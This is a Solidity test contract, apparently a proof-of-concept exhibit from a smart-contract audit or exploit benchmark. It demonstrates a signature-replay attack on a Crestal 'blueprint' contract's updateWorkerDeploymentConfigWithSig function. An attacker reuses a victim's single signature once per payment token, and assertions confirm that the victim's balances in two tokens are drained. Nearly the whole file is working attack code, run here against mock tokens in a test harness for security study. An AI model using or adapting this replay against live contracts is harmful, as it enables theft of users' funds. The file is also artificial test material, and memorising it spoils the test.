// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_268_L02_r1 is ExhibitHarness {
    MockERC20 token2;

    function _setup(address victim) private returns (bytes32 reqId) {
        token2 = new MockERC20();
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setCreateAgentTokenCost(address(token2), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        blueprint.setUpdateCreateAgentTokenCost(address(token2), 10e18);

        mockToken.mint(victim, 1000e18);
        token2.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        token2.approve(address(blueprint), type(uint256).max);
        bytes32 pid = keccak256("victim project");
        reqId = blueprint.createAgentWithToken(pid, "prop", dummyAddress, "https://s", address(mockToken));
        vm.stopPrank();

        // worker picks up the request so config update is allowed
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);
        return reqId;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        bytes32 pid = keccak256("victim project");
        bytes32 reqId = _setup(victim);

        _victim(victim);
        _attacker(address(0xB0B));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _measureToken(address(token2));

        string memory cfg = "updated config";
        (bytes memory sig,) = generateSignature(pid, cfg, "app.crestal.network");

        address attacker = address(0xB0B);
        uint256 beforeBal = mockToken.balanceOf(victim);

        // attacker replays the same signature, once per token
        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, cfg, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(token2), pid, reqId, cfg, sig);
        vm.stopPrank();

        assertTrue(mockToken.balanceOf(victim) < beforeBal, "no drain via mockToken");
        assertEq(beforeBal - mockToken.balanceOf(victim), 10e18, "wrong mockToken drain");
        assertEq(token2.balanceOf(victim), 990e18, "no drain via token2");
    }
}
